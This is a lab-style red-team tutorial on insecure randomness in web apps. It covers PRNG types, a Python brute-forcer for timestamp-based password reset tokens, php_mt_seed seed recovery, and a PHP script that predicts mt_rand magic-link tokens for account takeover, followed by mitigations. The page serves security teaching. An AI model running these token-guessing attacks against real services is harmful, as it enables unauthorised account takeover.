---
title: "Insecure Randomness"
date: 2026-12-03
weight: 5
---

## 1. Introduction
- Insecure randomness occurs when web applications use predictable or poorly generated random values, making them vulnerable to attacks. While randomness is essential for securing tokens, session IDs, and cryptographic keys, insecure implementation can allow attackers to exploit these predictable values to bypass authentication, hijack sessions, or even decrypt sensitive data.

- In this session, we will explore techniques to identify and exploit vulnerabilities caused by insecure randomness. This will provide you with the knowledge to assess and enhance the security of web applications by ensuring proper random number generation practices.



## 2. Types of Random Number Generators

### 2.1 True Random Number Generator (TRNG)
- TRNGs generate randomness by relying on unpredictable physical phenomena like thermal noise or radioactive decay. Since these generators stem from natural events, they produce inherently random values.
- TRNGs are commonly used in highly sensitive cryptographic operations, such as generating the keys for algorithms like RSA, or ECC. These keys are then used in tasks like encryptions, digital signatures, and certification creation, where unpredictability is crucial for security. 
- However, TRNG require specialized hardware and can be slower than other RNGs, making them less suitable for tasks for requireing rapid number generation.
![TRNGs](/resources_webapp_redteaming/trngs.svg)


- As shown in the above figure, the basic workflow includes capturing a seeding value from a natural unpredictable physical source. This value is then fed into hardware that performs a non-deterministic transformatin to generate a sequence of truly random, unpredictable numbers. 
- The output of TRNGs cant be predicted or reproduced, making them ideal for  high security cryptographic operations.

### 2.2 Pseudorandom Number Generator (PRNG)
- PRNGs, unlike TRNGs, generate random numbers algorithmically based on an intial seed value. While they may appear random, they are deterministric, meaning the same seed will always produce the same sequence of the numbers.
- PRNGs are faster and more efficient than TRNGs and are suitabel for applications that quickly need large quantities of random numbers, like simulations or gaming. 
- However, since they are algorithmic, predictability becomes risk if an attacker can deduce the seed or its generation method.

#### 2.2.1 Statistical PRNG
- Statistical PRNG are designed to produce numbers that pass statistical randomness tests, meaning the numbers appear random and lack obvious patterns. These generators are widely used in non-security applications such as simulations, statistical sampling, and gaming, where randomness is required but not in a security critical context.
- however, statistical PRNGs are deterministic by nature, meaning the same seed value will always produce the same sequence of numbers. This predictability makes them unsuitable for cryptographic tasks where unpredictability is paramount.


#### 2.2.2 Cryptographically Secure PRNG (CSPRNG)
- A CSPRNG is a form of PRNG designed for cryptographic purposes, where randomness must be unpredictable and resistant to attack. Unlike statistical PRNGs, CSPRNGs produce computationally infeasible outputs to reverse engineer, even if some of the output or internal state is known.
- CSPRNGs are critical in security sensitive applications, including encryptions key generation, sessions tokens, and secure random number generations for protocols. These generators must meet stringent requirements to ensure their output cant be predicted, providing strong protection against cryptographic attacks.
- While they may be slower than statistical PRNGs due to additional security measures, they are essential for ensuring the integrity and security of cryptographic operations.






## 3. Weak or Insufficient Entropy
- This technique will cover a scenario where random number generatin suffers from poor or insufficient entropy. As discussed earlier, entropy refers to the unpredictability or randomness in a system, often derived from sources like environmental factors.
- When these entropy sources are weak or insufficient, the generated random values are not truely random and become vulnerable to attacks.

- For example, if an encryption key is generated using lwo-entropy data, such as a timestamp, an attacker could use this predictable information to reduce the complexity of finding the key. 
- Similarly, poor entropy sources, like system clocks, or predictable user inputs, can lead to weak randomness in applications.

### 3.1 Practical Scenario
- In this scenario, an attacker can exploit predictability of the entropy to determine the values produced by the random number generator.
- We will see how entropy in token generation leads to security vulnerabilit

- Let’s break down the server-side logic that producing the token. Below is the code responsible for generating the reset token:
```php
$stmt = $db->prepare("SELECT * FROM users WHERE username = :username");
        $stmt->execute([':username' => $user_id]);
        $user = $stmt->fetch(PDO::FETCH_ASSOC);
        if ($user) {
	        $token = $user_id . time();
            $update = $db->prepare("UPDATE users SET reset_token = :token WHERE username = :username");
        ...
```

- This token is a simple concatenation of the username and the current timestamp produced by the time() function.
- If we open a mailbox by logging in with the email victim creds, You will see the password reset email like this:
![rng_practical](/resources_webapp_redteaming/rng_practical.png)

- **Exploitation**
    - An attacker can exploit the weak entropy in the reset token by visiting the following reset link: for example: `http://random.thm:8090/case/reset_password.php?token={Username}{timestamp_of_token_generation}`
    - Since the token is generated by cancatenating username with the result of `time()` function, the attacker knows that the `time()` value represents the timestamp when the reset link was created. With this knowledge, the attacker can perform bruteforce attack by guessing nearby timestamps, either manually by trying timestamps a few-seconds before and after the reset request or throuth automation using a script.
    - Below is a python script that accept command line arguement for the username and timestamp and bruteforces the reset token by attempting timestamps within 5 minute before provided timestamp. [This](https://www.unixtimestamp.com/) websits can be used to get the current UNIX timestamp.
    - You can adjust the time range by changing `-300` to any other value (in seconds) to avoid too long or testing more specific time window. For example, `-600` will try tokens within range of `-10` minutes instead of `5`.
```python
import requests
import sys

def brute_force_token(username, start_timestamp):
    url = "http://random.thm:8090/case/reset_password.php"

    # try token within a range of -5 mins
    for i in range(-300, 0):
        current_timestamp = start_timestamp + i
        token = f"{username}{current_timestamp}"
        params = {'token': token}

        response = requests.get(url, params=params)

        # check if the token is valid
        if "Invalid or expired token" not in response.text:
            print(f"Correct token identified: {token}")
            return token
        else:
            print(f"Tried token: {token} (INvalid)")

    print("No valid token found in the given range")
    return None

if len(sys.argv)  != 3:
    print("Usage: python exploit.py <username> <unixtimestamp>")
    sys.exit(1)

username = sys.argv[1]
start_timestamp = int(sys.argv[2])

brute_force_token(username, start_timestamp)

# running for last 5min
# find the current timestamp first with `python3 -c "import time; print(int(time.time()))"`
# Then run the exploit for user `victim`
# python3 exploit.py victim 1796328667
```


## 4. Predictable Seed in PRNGs
- In this task, the focus shifts to cases where a predictable seed is used to intialize PRNGs.
- If the seed is weak or predictable, an attacker can reproduce the entire sequence of random numbers, leading to severe vulnerabilities in the systems that rely on these random values.
- An example of the impact of predictable seeding is in `CAPATCHA` values ahead of time, allowing them to bypass the CAPATCHA and access restricted areas of application without solving it.

- This issue manifests in systems in systems like lottey or game applications, where PRNGs determine the outcome of random draws. When these generators are seeded with predictable values, such as timestamps, attackers can manipulate the system by predicting the outcome, ensuring they win consistently. 
- By exploiting the predictable PRNG seed, the attacker can reverse engineer or replicate the same random sequende, breaking the system's fairness.

### 4.1 Practical Scenario
- In this scenario, we will explore how using predictable seeds to generate tokens in a magic link login system can lead to account takeover.
- The magic link is generated using PHP's [mt_rand()](https://www.php.net/manual/en/function.mt-rand.php) functin, which is seeded with a combination of the CRC32 value of the user's email address and random constant. By analysing the token generation process, an attacker can reverse engineer the seed and predict valid tokens.
- **Analysis of Magixc Link FEature**
    - Magic Link feature allows Users to log in through a magic link sent to their email. Users use this feature to send a magic link to their email. 
    - For example, magic link received in user's mail look like `http://random.thm:8090/case/magic_link_login.php?token=MTEzNTUwODU0MQ==`
    - where, The token (`MTEzNTUwODU0MQ==`) is a base64-encoded version of a random number generated using PHP’s `mt_rand()` function.
- **Analyis of Server side code**
    - To generate the token in the magic link, the server uses PHP's `mt_rand()` function.
    ```php
    mt_srand(CONSTANT_VALUE + crc32($email));
    $random_number = mt_rand();
    $token = base64_encode($random_number);
    ```
    - When a user requests a magic link, the server first seeds the random number generator `mt_rand()` using a combination of dynamic values. The seed is determined by the CRC32 value of the user's email address plus the constant value. These two elements are combined to form a seed passed to `mt_srand()` function, intializing PHP's `mt_rand()` pseurandom number generator.
    - Once the seed is set, the server generates a random number using `mt_rand()`, which is base64 encoded to create the token embedded in the magic link sent to user's email.
    - The use of PHP's `mt_rand()` functin weakens the security of the system. It is pseurandom number generator which means that its output entirely determined by the seed. Once the seed is known, all subsequent outputs of `mt_rand()` can be predicted. 
    - Unlike cryptographically secure random number generators, which use entropy from unpredictable sources, `mt_rand()` is deterministic and vulnerable to reverse engineering.

- **Exploitation**
    - To proceed with the attack, we need to decode the base64 token `MTEzNTUwODU0MQ==` and retrieve the original random number generated by the server. This number is the direct output of PHPs `mt_rand()` function, which was seeded with a predictable value. Lets say: `1135508541`
    - The primary tool we'll use to exploit this vulnerability is [php_mt_seed](https://www.openwall.com/php_mt_seed/) which is specifically designed to crack the seed of PHP's `mt_rand()` function based on the output of RNG. Once you provide `php_mt_seed` with the `mt_rand()` output, it calculate possible seed values that could have produced that output. We can learn more technical explaination about math behind this at [here](https://www.ambionics.io/blog/php-mt-rand-prediction).
    - You can download the `php_mt_seed` [here](https://www.openwall.com/php_mt_seed/php_mt_seed-4.0.tar.gz).
    - The next step with the tool setup is to crack the seed based on the decoded random number from the token. 
    ```php
    cd /opt/php_mt_seed/
    # it may take over 5 mins to show result
    # Result will list all the possible seeds that mt_rand could generated number 1135508541
    ./php_mt_seed 1135508541
    // seed = 0x318ff649 = 831518281 (PHP 5.2.1 to 7.0.x; HHVM)
    // seed = 0x39dc3504 = 970732804 (PHP 7.1.0+)
    // seed = 0x6d8817a7 = 1837635495 (PHP 5.2.1 to 7.0.x; HHVM)
    // seed = 0x6d8817a7 = 1837635495 (PHP 7.1.0+)
    // seed = 0xbe3249b3 = 3190966707 (PHP 5.2.1 to 7.0.x; HHVM)

    // for user: magic@mail.random.thm
    // find out the crc 32 value of email
    // crc32 output in hex, convert to dec using bash.
    echo $(( 0x$(echo -n "magic@mail.random.thm" | crc32 /dev/stdin))) #970731467

    // find the constant, possible constants
    // constant_value = $seed - CRC32($email)
    constant=$(($seed - 970731467))
    // for seed:831518281, constant=-139213186 
    // for seed:970732804, constant=1337
    // for seed:1837635495, constant=866904028
    // for seed:3190966707, constant=2220235240

    // lets find do the request to the local webserver that finds the token
    curl http://localhost:8181/magic_link_login.php?email=magic@mail.random.thm&constant=1337
    // try the requsting target server with the magic link, and above generated tokens
    curl http://random.thm:8090/case/magic_link_login.php?token={predicted_token} 
    
    # doing the same for user, hr@mail.random.thm, with the same constant value:1337
    curl http://localhost:8181/magic_link_login.php?email=hr@mail.random.thm&constant=1337
    ```

    - To identify the the correct seed, each one must be tested in environment individually, in our case random number `1135508541` was generted through the seed `970732804`.
    - Once you have identified the correct seed, you can identify the constant value that server used to prepare the seed. All you need to do is subtract the CRC32 value of `magic@mail.random.thm` from the seed.
    - An attacker only needs the target's email address to log in as someone else. Once they have email, the attacker can calculate the CRC32 of the email, add `1337` to it, and use the resulting seed with `mt_srand()`. 
    - This allows the attacker to predict the exact token generated for the target, enabling them to bypass authentication and log in as that user without knowing the password.
    
    - In the attacker machin, copy and paste following code to the file called `magic_link_login.php` and then use the command `php -S 0.0.0.0:8181` to utilise PHP's built-in webserver for us to access the script.
    - The script will generate 10 tokens based on a seed comprising a conastant value and an email address.
    - The script will accept the constat value and email as input and generate the corresponding tokens. 
    - To use the script, simply navigate to the following url with the desired parameters: `http://attacker_machine_ip::/8181/magic_link_login.php?email={email}&constant={constant}`
```php
<?php
if (isset($_GET['email']) && isset($_GET['constant']) && is_numeric($_GET['constant'])) {
    $email = $_GET['email'];
    $constant = (int)$_GET['constant']; 

    if (filter_var($email, FILTER_VALIDATE_EMAIL)) {
        $seed = crc32($email) + $constant;
        mt_srand($seed);

        echo "<h3>Predicted Magic Link Tokens for $email</h3>";
        for ($i = 0; $i < 10; $i++) {
            $random_number = mt_rand();
          
            $token = base64_encode($random_number);
            echo "Predicted magic link token " . ($i + 1) . ": " . $token . "<br>";
        }
    } else {
      
        echo "<div style='color:red;'>Invalid email format. Please provide a valid email.</div>";
    }
} else {
    echo "<div style='color:red;'>Please provide valid GET parameters: 'email' (valid email address) and 'constant' (numeric value).</div>";
}
?>
```

## 4. Mitigations
- When discussing best practices for identifying and mitigating insecure randomness, it's important to address both pentesters and secure coders, as their perspectives and responsibilities differ. Here's a breakdown of the best practices for each:

- **Pentesters**


    - **Identify Weak Randomness in Code:** During code reviews or application assessments, look for the use of weak random number generators like `mt_rand()` or `rand()`, especially when they generate security-sensitive values like session tokens or password reset links.
    - **Reverse Engineer Predictable Tokens:** Attempt to exploit predictable randomness by reverse-engineering the seed used in PRNGs. Tools like `php_mt_seed` can help pentesters demonstrate how predictable tokens (e.g., magic links) can be recreated. Test for weak or predictable seeds like timestamps, IP addresses, or user-specific values.
    - **Test Token Exhaustion:** If Cryptographically Secure Pseudorandom Number Generators (CSPRNGs) are not used, run brute-force or replay attacks against generated tokens, session IDs, or other randomness-dependent features. Ensure that tokens are not guessable or predictable. 
- **Secure Code Developers**
    - **Use Cryptographically Secure PRNGs:** Always use CSPRNGs, such as `random_bytes()` or `openssl_random_pseudo_bytes()` in PHP or `java.security.SecureRandom` in Java. These CSPRNGs are designed to generate unpredictable values suitable for security-critical applications like session tokens, API keys, or password reset tokens. 
    - **Avoid Predictable Seed Values:** Never use predictable values like the current timestamp, IP address, or process ID for seeding random number generators. These values can be easily guessed or reverse-engineered by attackers. Instead, use entropy from cryptographic sources or **system-provided randomness** (e.g., `/dev/urandom` in Linux).
    - **Regenerate Randomness for Every Critical Operation:** Avoid reusing random values or seeds across multiple requests or users. Regenerate fresh randomness for each operation that requires secure tokens, such as session management, password resets, or magic links.
    - **Use Strong Algorithms for Key Generation:** When generating cryptographic keys, always use secure key generation functions that derive keys from strong sources of entropy. For example, in PHP, you can use `openssl_pkey_new()` for RSA key generation, which relies on secure randomness. 
    - Through thorough testing techniques and secure coding practices, both pentesters and secure developers can ensure the elimination of vulnerabilities related to insecure randomness. 



























